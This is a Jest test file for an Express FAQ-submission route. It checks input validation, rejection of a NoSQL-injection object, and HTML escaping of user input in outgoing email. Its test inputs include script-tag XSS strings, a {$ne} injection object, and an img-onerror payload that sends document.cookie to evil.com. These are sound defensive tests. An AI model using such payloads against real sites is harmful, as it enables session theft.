// Mock dependencies
jest.mock("../../utils/helpers", () => {
  const actual = jest.requireActual("../../utils/helpers");
  return {
    sanitizeString: jest.fn(actual.sanitizeString),
    escapeHtml: jest.fn(actual.escapeHtml),
  };
});
jest.mock("nodemailer");

const nodemailer = require("nodemailer");
const { sanitizeString, escapeHtml } = require("../../utils/helpers");

// We need to create an Express app and mount the route to test it
const express = require("express");
const request = require("supertest");

// Create a minimal Express app with the FAQ route
const faqRoutes = require("../faqRoutes");

let app;
beforeEach(() => {
  jest.clearMocks();

  app = express();
  app.use(express.json());
  app.use("/api/faq", faqRoutes);

  // Mock successful email send by default
  nodemailer.createTransport.mockReturnValue({
    sendMail: jest.fn().mockResolvedValue({ messageId: "mock-message-id" }),
  });
});

describe("POST /api/faq/ask — XSS Prevention & Input Validation", () => {
  // ── Input validation ──────────────────────────────────────────────

  test("returns 400 when name is missing", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({ email: "user@test.com", message: "Hello" });

    expect(res.status).toBe(400);
    expect(res.body.message).toMatch(/required/i);
  });

  test("returns 400 when email is missing", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({ name: "Test User", message: "Hello" });

    expect(res.status).toBe(400);
    expect(res.body.message).toMatch(/required/i);
  });

  test("returns 400 when message is missing", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({ name: "Test User", email: "user@test.com" });

    expect(res.status).toBe(400);
    expect(res.body.message).toMatch(/required/i);
  });

  test("returns 400 when email format is invalid", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({
        name: "Test User",
        email: "not-an-email",
        message: "Hello",
      });

    expect(res.status).toBe(400);
    expect(res.body.message).toMatch(/valid email/i);
  });

  // ── NoSQL injection prevention ────────────────────────────────────

  test("returns 400 when name is an object (NoSQL injection)", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({
        name: { $ne: "" },
        email: "user@test.com",
        message: "Hello",
      });

    expect(res.status).toBe(400);
    expect(res.body.message).toMatch(/required/i);
    // Nodemailer should NOT be called
    expect(nodemailer.createTransport().sendMail).not.toHaveBeenCalled();
  });

  // ── XSS escaping in email content ─────────────────────────────────

  test("escapes HTML in name field when sending email", async () => {
    await request(app)
      .post("/api/faq/ask")
      .send({
        name: '<script>alert("xss")</script>',
        email: "user@test.com",
        message: "Hello",
      });

    const sendMail = nodemailer.createTransport().sendMail;
    expect(sendMail).toHaveBeenCalled();

    // The email HTML should contain escaped version, not raw script tag
    const emailHtml = sendMail.mock.calls[0][0].html;
    expect(emailHtml).not.toContain("<script>");
    expect(emailHtml).toContain("&lt;script&gt;");
  });

  test("escapes HTML in message field when sending email", async () => {
    await request(app)
      .post("/api/faq/ask")
      .send({
        name: "Test User",
        email: "user@test.com",
        message: '<img src=x onerror="fetch(\'https://evil.com/steal?c=\'+document.cookie)">',
      });

    const sendMail = nodemailer.createTransport().sendMail;
    expect(sendMail).toHaveBeenCalled();

    const emailHtml = sendMail.mock.calls[0][0].html;
    expect(emailHtml).not.toContain("<img");
    expect(emailHtml).not.toContain("onerror");
    expect(emailHtml).not.toContain("fetch");
    expect(emailHtml).toContain("&lt;img");
  });

  test("escapes HTML in email address field (in name/display context)", async () => {
    await request(app)
      .post("/api/faq/ask")
      .send({
        name: 'John "<script>alert(1)</script>" Doe',
        email: "user@test.com",
        message: "Help needed",
      });

    const sendMail = nodemailer.createTransport().sendMail;
    const emailHtml = sendMail.mock.calls[0][0].html;

    // The name in the email subject should be escaped
    expect(sendMail.mock.calls[0][0].subject).not.toContain("<script>");
    // The name in the email body should be escaped
    expect(emailHtml).not.toContain("<script>");
    expect(emailHtml).toContain("&lt;script&gt;");
  });

  test("passes valid emails through correctly without breaking functionality", async () => {
    const res = await request(app)
      .post("/api/faq/ask")
      .send({
        name: "John Doe",
        email: "john@example.com",
        message: "I need help with my booking.",
      });

    expect(res.status).toBe(200);
    expect(res.body.message).toMatch(/thank you|submitted/i);

    const sendMail = nodemailer.createTransport().sendMail;
    expect(sendMail).toHaveBeenCalled();

    // The replyTo should be the original email (not escaped)
    expect(sendMail.mock.calls[0][0].replyTo).toBe("john@example.com");

    // The email HTML should be a valid HTML document
    const emailHtml = sendMail.mock.calls[0][0].html;
    expect(emailHtml).toContain("John Doe");
    expect(emailHtml).toContain("I need help with my booking.");
  });
});
